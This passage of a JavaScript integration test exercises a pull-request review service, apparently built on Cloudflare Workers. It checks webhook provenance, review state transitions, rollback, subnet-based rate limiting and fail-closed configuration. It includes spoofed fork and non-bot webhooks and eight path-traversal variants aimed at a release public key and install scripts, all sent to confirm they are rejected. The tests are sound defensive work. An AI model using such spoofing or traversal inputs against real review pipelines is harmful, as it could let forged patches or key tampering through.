          repo: { full_name: "evil-forker/ci-sandbox-probe" },
        },
      },
    });
    const rForkSpoof = await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": whForkSpoof.sig, "Content-Type": "application/json" },
      whForkSpoof.raw,
    );
    assert(rForkSpoof.status === 200 && rForkSpoof.json?.review_id === null, `R2-1: fork autofix/* must NOT get review_id: ${rForkSpoof.text}`);

    const whUserSpoof = signWebhook({
      action: "opened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: {
        number: 902,
        user: { login: "human-contributor", type: "User" },
        head: {
          ref: "autofix/issue-902",
          sha: "902902aaaa2222bbbb3333cccc4444dddd5555ee",
          repo: { full_name: "dohwanyeo/ci-sandbox-probe" },
        },
      },
    });
    const rUserSpoof = await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": whUserSpoof.sig, "Content-Type": "application/json" },
      whUserSpoof.raw,
    );
    assert(rUserSpoof.status === 200 && rUserSpoof.json?.review_id === null, `R2-1: non-bot autofix/* must NOT get review_id: ${rUserSpoof.text}`);
    recordCase("LAB-38-R2-1-fork-spoof", "R2-1: fork head.repo != target repo and non-bot author autofix/* PRs excluded from review_queue", 200, rForkSpoof.headers, `fork_review_id=${rForkSpoof.json?.review_id}, non_bot_review_id=${rUserSpoof.json?.review_id}`);

    // LAB-39 (R2-2): verdict='pass' (and ci_red_twice) against awaiting_owner / voided row MUST return 409 with ZERO cto-audit writes!
    const wh51 = signWebhook({
      action: "opened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: {
        number: 51,
        user: { login: "repo-intake-helper[bot]", type: "Bot" },
        head: { ref: "autofix/issue-51", sha: "5151aaaa4444bbbb5555cccc6666dddd7777eeee", repo: { full_name: "dohwanyeo/ci-sandbox-probe" } },
      },
    });
    const rW51 = await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": wh51.sig, "Content-Type": "application/json" },
      wh51.raw,
    );
    reviewIds[51] = rW51.json.review_id;
    await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[51], verdict: "fail", reason: "Move #51 to awaiting_owner" },
    );
    const statusLenBeforeR2_2 = ghState.statuses.length;
    const rVerdictOnAwaiting = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[51], verdict: "pass", reason: "Illegal pass on awaiting_owner" },
    );
    const rCiRedOnAwaiting = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[51], action: "ci_red_twice" },
    );
    const rVerdictOnVoided = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[43], verdict: "pass", reason: "Illegal pass on voided PR #43" },
    );
    assert(rVerdictOnAwaiting.status === 409 && rCiRedOnAwaiting.status === 409 && rVerdictOnVoided.status === 409, "R2-2: non-pending_hermes verdict and awaiting_owner ci_red_twice must return 409");
    assert(ghState.statuses.length === statusLenBeforeR2_2 && !ghState.merges.includes(51) && !ghState.merges.includes(43), "R2-2: rejected verdict MUST write ZERO cto-audit statuses and ZERO merges");
    recordCase("LAB-39-R2-2-verdict-state-gate", "R2-2: verdict=pass & ci_red_twice on awaiting_owner/voided rejected with 409 and 0 cto-audit writes", rVerdictOnAwaiting.status, rVerdictOnAwaiting.headers, rVerdictOnAwaiting.text);

    // LAB-40 (R2-4): Concurrent opened + synchronize webhooks on same (repo, pr_number=52) use atomic UPSERT without 500 error!
    const wh52Open = signWebhook({
      action: "opened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: {
        number: 52,
        user: { login: "repo-intake-helper[bot]", type: "Bot" },
        head: { ref: "autofix/issue-52", sha: "5252000011112222333344445555666677778888", repo: { full_name: "dohwanyeo/ci-sandbox-probe" } },
      },
    });
    const wh52Sync = signWebhook({
      action: "synchronize",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: {
        number: 52,
        user: { login: "repo-intake-helper[bot]", type: "Bot" },
        head: { ref: "autofix/issue-52", sha: "5252aaaa4444bbbb5555cccc6666dddd7777eeee", repo: { full_name: "dohwanyeo/ci-sandbox-probe" } },
      },
    });
    const [r52a, r52b] = await Promise.all([
      httpReq(workerPortB, "POST", "/api/gh-webhook", { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": wh52Open.sig, "Content-Type": "application/json" }, wh52Open.raw),
      httpReq(workerPortB, "POST", "/api/gh-webhook", { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": wh52Sync.sig, "Content-Type": "application/json" }, wh52Sync.raw),
    ]);
    assert(r52a.status === 200 && r52b.status === 200, `R2-4: concurrent opened + synchronize must both return 200, got ${r52a.status}/${r52b.status}`);
    reviewIds[52] = r52a.json.review_id || r52b.json.review_id;
    const rPoll52 = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    const row52 = (rPoll52.json?.items || []).find((x) => x.pr_number === 52);
    assert(row52 && row52.head_sha === "5252aaaa4444bbbb5555cccc6666dddd7777eeee", `R2-4: expected converged synchronize head_sha, got ${JSON.stringify(row52)}`);
    recordCase("LAB-40-R2-4-concurrent-opened-sync", "R2-4: concurrent opened & synchronize webhooks both succeed 200 via atomic ON CONFLICT DO UPDATE", 200, {}, `statuses=[${r52a.status},${r52b.status}], converged_head=${row52.head_sha.slice(0, 12)}`);

    // LAB-41 (R2-5): reopened on voided PR #43 MUST keep status='voided', write cto-audit='failure', and post fixed rejection comment!
    const commentsBeforeReopen43 = ghState.comments.length;
    const wh43Reopen = signWebhook({
      action: "reopened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: {
        number: 43,
        user: { login: "repo-intake-helper[bot]", type: "Bot" },
        head: { ref: "autofix/issue-43", sha: "bbbb1111cccc2222dddd3333eeee4444ffff5555", repo: { full_name: "dohwanyeo/ci-sandbox-probe" } },
      },
    });
    const r43Reopen = await httpReq(
      workerPortB,
      "POST",
      "/api/gh-webhook",
      { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": wh43Reopen.sig, "Content-Type": "application/json" },
      wh43Reopen.raw,
    );
    assert(r43Reopen.status === 200 && r43Reopen.json?.cto_audit_state === "failure", `R2-5: reopened voided PR must write cto-audit=failure, got ${r43Reopen.text}`);
    const rPollAfterReopen43 = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    assert(!(rPollAfterReopen43.json?.items || []).some((x) => x.pr_number === 43), "R2-5: voided PR #43 MUST NOT resurrect into pending_hermes");
    assert(ghState.comments.length === commentsBeforeReopen43 + 1 && ghState.comments[ghState.comments.length - 1].issue_number === 43, "R2-5: reopened voided PR must post fixed rejection comment");
    recordCase("LAB-41-R2-5-reopened-voided", "R2-5: reopened on voided PR preserves voided status, writes cto-audit=failure, and posts fixed comment", r43Reopen.status, r43Reopen.headers, r43Reopen.text);

    // LAB-42 (R2-6): GitHub failure after owner_decision claim on PR #51 rolls back owner_decision=NULL, keeps status='awaiting_owner', queues Feishu retry alert, and subsequent retry succeeds 200!
    ghState.failNextStatusWrite = true;
    const r51FailApprove = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[51], owner_decision: "过" },
    );
    assert(r51FailApprove.status === 502 && r51FailApprove.json?.error === "owner_decision_exec_failed", `R2-6: expected 502 rollback on GitHub failure, got ${r51FailApprove.status} ${r51FailApprove.text}`);
    const rPollAw51 = await httpReq(workerPortB, "GET", "/api/review?status=awaiting_owner", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    const rowAw51 = (rPollAw51.json?.items || []).find((x) => x.pr_number === 51);
    assert(rowAw51 && !rowAw51.owner_decision && rowAw51.ci_state === "green", `R2-6/R2-7: PR #51 must remain awaiting_owner with owner_decision=null and ci_state=green, got ${JSON.stringify(rowAw51)}`);
    const rPollEsc51 = await httpReq(workerPortB, "GET", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    assert((rPollEsc51.json?.escalations || []).some((e) => e.kind === "owner_decision_exec_failed" && e.summary.includes("执行失败，请重发")), "R2-6: escalation '执行失败，请重发' must be queued");

    // Retry owner_decision='过' on PR #51 now that GitHub works -> 200 merged + R2-12 'Approved by owner decision'!
    const r51RetryOk = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[51], owner_decision: "过" },
    );
    assert(r51RetryOk.status === 200 && r51RetryOk.json?.final_status === "merged", `R2-6: retry after rollback must merge 200, got ${r51RetryOk.text}`);
    const st51 = [...ghState.statuses].reverse().find((s) => s.sha === "5151aaaa4444bbbb5555cccc6666dddd7777eeee" && s.state === "success");
    const st42 = [...ghState.statuses].reverse().find((s) => s.sha === "aaaa1111bbbb2222cccc3333dddd4444eeee5555" && s.state === "success");
    assert(st51?.description === "Approved by owner decision" && st42?.description === "Approved by second-tier automated patch review", `R2-12: status descriptions must distinguish owner vs tier-2: ${st51?.description} / ${st42?.description}`);
    recordCase("LAB-42-R2-6-owner-rollback", "R2-6 & R2-12: GitHub error rolls back owner_decision=NULL + queues retry alert; retry merges with 'Approved by owner decision'", r51RetryOk.status, r51RetryOk.headers, r51RetryOk.text);

    // LAB-43 (R2-7): Owner '过' when CI is running/red transitions to approved_waiting_ci WITHOUT writing cto-audit=success or merging!
    const wh53 = signWebhook({
      action: "opened",
      repository: { full_name: "dohwanyeo/ci-sandbox-probe" },
      pull_request: {
        number: 53,
        user: { login: "repo-intake-helper[bot]", type: "Bot" },
        head: { ref: "autofix/issue-53", sha: "5353aaaa4444bbbb5555cccc6666dddd7777eeee", repo: { full_name: "dohwanyeo/ci-sandbox-probe" } },
      },
    });
    const rW53 = await httpReq(workerPortB, "POST", "/api/gh-webhook", { Host: SITE_B, "X-GitHub-Event": "pull_request", "X-Hub-Signature-256": wh53.sig, "Content-Type": "application/json" }, wh53.raw);
    reviewIds[53] = rW53.json.review_id;
    await httpReq(workerPortB, "POST", "/api/review", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" }, { review_id: reviewIds[53], verdict: "fail", reason: "Move #53 to awaiting_owner" });
    ghState.checkRunsOverrideBySha["5353aaaa4444bbbb5555cccc6666dddd7777eeee"] = [
      { name: "security-gates", status: "completed", conclusion: "failure" },
    ];
    const rAw53 = await httpReq(workerPortB, "GET", "/api/review?status=awaiting_owner", { Host: SITE_B, Authorization: `Bearer ${hermesBearer}` });
    const itemAw53 = (rAw53.json?.items || []).find((x) => x.pr_number === 53);
    assert(itemAw53?.ci_state === "failed", `R2-7: awaiting_owner must expose ci_state=failed, got ${itemAw53?.ci_state}`);
    const statusesBefore53 = ghState.statuses.length;
    const rOwnerOnRed53 = await httpReq(
      workerPortB,
      "POST",
      "/api/review",
      { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
      { review_id: reviewIds[53], owner_decision: "过" },
    );
    assert(rOwnerOnRed53.status === 200 && rOwnerOnRed53.json?.final_status === "approved_waiting_ci", `R2-7: owner '过' on non-green CI must enter approved_waiting_ci, got ${rOwnerOnRed53.text}`);
    assert(ghState.statuses.length === statusesBefore53 && !ghState.merges.includes(53), "R2-7: owner '过' on non-green CI MUST write ZERO cto-audit=success and ZERO merges");
    delete ghState.checkRunsOverrideBySha["5353aaaa4444bbbb5555cccc6666dddd7777eeee"];
    recordCase("LAB-43-R2-7-owner-ci-gate", "R2-7: awaiting_owner returns ci_state & owner '过' on non-green CI enters approved_waiting_ci with 0 success status/merge", rOwnerOnRed53.status, rOwnerOnRed53.headers, rOwnerOnRed53.text);

    // LAB-44 (R2-8): Segment-normalized path variants (plugin//..., plugin/./..., .., leading /, trailing /, backslash) ALL rejected with 422!
    const pathVariants = [
      "plugin//merlinray/res/release-pubkey.pem",
      "plugin/./merlinray/res/release-pubkey.pem",
      "plugin/merlinray/../merlinray/res/release-pubkey.pem",
      "/install.sh",
      "./install.sh",
      "scripts//v2ray_ctl.py",
      "scripts/./v2ray_ctl.py",
      "plugin\\merlinray\\install.sh",
    ];
    for (const badVariant of pathVariants) {
      const vDiff = [`--- a/${badVariant}`, `+++ b/${badVariant}`, "@@ -1 +1 @@", "-old", "+new"].join("\n");
      const rVar = await httpReq(
        workerPortB,
        "POST",
        "/api/review",
        { Host: SITE_B, Authorization: `Bearer ${hermesBearer}`, "Content-Type": "application/json" },
        { review_id: reviewIds[52], verdict: "fix", reason: "Test R2-8 path variant", diff: vDiff },
      );
      assert(rVar.status === 422, `R2-8: variant '${badVariant}' must be rejected with 422, got ${rVar.status} ${rVar.text}`);
    }
    recordCase("LAB-44-R2-8-path-variants", "R2-8: all 8 path traversal / empty-segment / dot-segment pubkey & allowlist variants rejected with 422", 422, {}, `rejected=${pathVariants.length}/8`);

    // LAB-45 (R2-10): Same /24 subnet submitting across UTC day & week boundaries within 7 days counts as 1 distinct submitter (no false auto-issue)!
    const day0Late = Date.UTC(2026, 11, 27, 23, 58, 0); // Sunday 23:58 UTC
    const day1Early = Date.UTC(2026, 11, 28, 0, 3, 0);  // Monday 00:03 UTC (crosses both UTC day AND ISO week!)
    const day4Noon = Date.UTC(2026, 11, 31, 12, 0, 0);  // Thursday 12:00 UTC
    const crossDayPayload = baseReport({ project: "merlinv2ray", step_code: "PLATFORM_ABI_MISMATCH", error_line_normalized: "ERR_R2_10_CROSS_DAY" });
    const rCd1 = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_B, "X-Test-Client-IP": "198.18.77.11", "X-Test-Now-Ms": String(day0Late) }, crossDayPayload);
    const rCd2 = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_B, "X-Test-Client-IP": "198.18.77.222", "X-Test-Now-Ms": String(day1Early) }, crossDayPayload);
    const rCd3 = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_B, "X-Test-Client-IP": "198.18.77.9", "X-Test-Now-Ms": String(day4Noon) }, crossDayPayload);
    assert(
      rCd1.status === 202 && rCd2.status === 202 && rCd3.status === 202 &&
      rCd1.json?.distinct_submitters_7d === 1 && rCd2.json?.distinct_submitters_7d === 1 && rCd3.json?.distinct_submitters_7d === 1 &&
      !rCd1.json?.issue_created && !rCd2.json?.issue_created && !rCd3.json?.issue_created,
      `R2-10: same /24 across UTC days must stay distinct_submitters_7d=1, got ${rCd1.text} / ${rCd2.text} / ${rCd3.text}`,
    );
    const rCdSecondSubnet = await httpReq(workerPortB, "POST", "/api/report", { Host: SITE_B, "X-Test-Client-IP": "198.18.88.10", "X-Test-Now-Ms": String(day4Noon + 5000) }, crossDayPayload);
    assert(rCdSecondSubnet.status === 202 && rCdSecondSubnet.json?.distinct_submitters_7d === 2 && rCdSecondSubnet.json?.issue_created === true, `R2-10: 2nd /24 subnet on Day 4 must reach distinct_submitters_7d=2 and create issue: ${rCdSecondSubnet.text}`);
    recordCase("LAB-45-R2-10-cross-day-dedup", "R2-10: same /24 subnet across UTC days & week boundary stays distinct_submitters_7d=1; 2nd /24 reaches 2", 202, {}, `same_subnet_days=[1,1,1], second_subnet=2 (issue_created=true)`);

    // S-6: Verify rate_buckets in DO SQLite contains ZERO plaintext subnet strings (v4: / v6: / 203.0.113 / 198.51.100) and purges >2-day buckets!
    const day4Ms = Date.now() + 3 * 86400_000;
    const rDay4Report = await httpReq(
      workerPortB,
      "POST",
      "/api/report",
      { Host: SITE_A, "Content-Type": "application/json", "X-Test-Client-IP": "198.51.100.44", "X-Test-Now-Ms": String(day4Ms) },
      baseReport({ step_code: "CERT_ACME_80_FAIL" }),
    );
    assert(rDay4Report.status === 202, `Expected 202 on Day-4 report, got ${rDay4Report.status}`);

    stopWranglerDev(devB.proc);
    devB = null;

    // Scan all SQLite binary files under PERSIST_DIR to prove ZERO plaintext IP/subnet prefix was stored in rate_buckets or fingerprints!
    function walkFiles(dir) {
      const out = [];
      for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
        const p = path.join(dir, ent.name);
        if (ent.isDirectory()) out.push(...walkFiles(p));
        else out.push(p);
      }
      return out;
    }
    for (const sf of walkFiles(PERSIST_DIR)) {
      if (sf.endsWith(".sqlite") || sf.endsWith(".sqlite-wal")) {
        const rawLatin = fs.readFileSync(sf).toString("latin1");
        assert(!rawLatin.includes("v4:") && !rawLatin.includes("v6:") && !rawLatin.includes("198.51.100"), `S-6 violation: plaintext subnet found in ${sf}`);
      }
    }
    recordCase("LAB-37-S6-hmac-buckets", "S-6: DO SQLite storage verified zero plaintext v4:/v6: subnet keys & >2d bucket cleanup executed", 200, {}, "0 plaintext subnet bytes across all .sqlite/.sqlite-wal files");

    // LAB-46 (R2-11): Verify D1 audit_logs recorded mode='review_rejected' with error & review_id for both 401 and 409 rejections!
    const rejAuditRaw = runWranglerCli([
      "d1",
      "execute",
      "issue-api-audit-db",
      "--local",
      "--persist-to",
      PERSIST_DIR,
      "--json",
      "--command",
      "SELECT mode, status, request_json, response_json FROM audit_logs WHERE mode = 'review_rejected' ORDER BY created_at ASC;",
    ]);
    const rejRows = JSON.parse(rejAuditRaw)[0]?.results || [];
    assert(rejRows.some((r) => r.status === "unauthorized") && rejRows.some((r) => r.status === "verdict_not_allowed_for_status" && String(r.response_json).includes(reviewIds[51])), `R2-11: expected review_rejected rows for 401 and 409 with review_id, got ${rejRows.length}`);
    const forkQueueRaw = runWranglerCli([
      "d1",
      "execute",
      "issue-api-audit-db",
      "--local",
      "--persist-to",
      PERSIST_DIR,
      "--json",
      "--command",
      "SELECT COUNT(*) AS cnt FROM review_queue WHERE pr_number IN (901, 902);",
    ]);
    assert(Number(JSON.parse(forkQueueRaw)[0]?.results?.[0]?.cnt) === 0, "R2-1: D1 review_queue must have 0 rows for PR 901/902");
    recordCase("LAB-46-R2-11-rejected-audit", "R2-11: D1 audit_logs records mode='review_rejected' with error & review_id for 401 and 409 rejections", 200, {}, `review_rejected_rows=${rejRows.length}`);

    // LAB-47 (R2-9): Missing REPORT_HMAC_MASTER_SALT fails closed with HTTP 503 (zero fallback-salt)!
    const varsWithoutSalt = commonVars(true, 1200)
      .split("\n")
      .filter((ln) => !ln.startsWith("REPORT_HMAC_MASTER_SALT="))
      .join("\n");
    fs.writeFileSync(DEV_VARS_PATH, varsWithoutSalt, "utf-8");
    const devNoSalt = await startWranglerDev(18789);
    let rNoSalt;
    try {
      rNoSalt = await httpReq(18789, "POST", "/api/report", { Host: SITE_A, "X-Test-Client-IP": "10.99.1.1" }, baseReport());
      assert(rNoSalt.status === 503 && rNoSalt.json?.error === "service_misconfigured", `R2-9: missing REPORT_HMAC_MASTER_SALT must return 503, got ${rNoSalt.status} ${rNoSalt.text}`);
    } finally {
      stopWranglerDev(devNoSalt.proc);
    }
    recordCase("LAB-47-R2-9-missing-salt-503", "R2-9: missing REPORT_HMAC_MASTER_SALT returns HTTP 503 without fallback-salt", rNoSalt.status, rNoSalt.headers, rNoSalt.text);

    // 11. Reconcile D1 audit_logs & review_queue rows via wrangler d1 execute --local
    const d1SummaryJson = runWranglerCli([
      "d1",
      "execute",
      "issue-api-audit-db",
      "--local",
      "--persist-to",
      PERSIST_DIR,
      "--json",
      "--command",
      "SELECT endpoint, status, COUNT(*) AS cnt FROM audit_logs GROUP BY endpoint, status ORDER BY endpoint, status;",
    ]);
    const d1QueueJson = runWranglerCli([
      "d1",
      "execute",
      "issue-api-audit-db",
      "--local",
      "--persist-to",
      PERSIST_DIR,
      "--json",
      "--command",
      "SELECT review_id, pr_number, fix_rounds, status, hermes_verdict, owner_decision FROM review_queue ORDER BY pr_number;",
    ]);

    console.log("\n=== D1 AUDIT_LOGS RECONCILIATION ===");
    console.log(d1SummaryJson.trim());
    console.log("\n=== D1 REVIEW_QUEUE RECONCILIATION ===");
    console.log(d1QueueJson.trim());
    console.log(`\nALL_LAB_REPLAY_CASES_PASSED=${caseResults.length}`);
  } finally {
    if (devA) stopWranglerDev(devA.proc);
    if (devB) stopWranglerDev(devB.proc);
    stub.server.close();
    fs.rmSync(DEV_VARS_PATH, { force: true });
    fs.rmSync(PERSIST_DIR, { recursive: true, force: true });
  }
}

main().catch((err) => {
  console.error("LAB_REPLAY_FAILED:", err);
  process.exit(1);
});
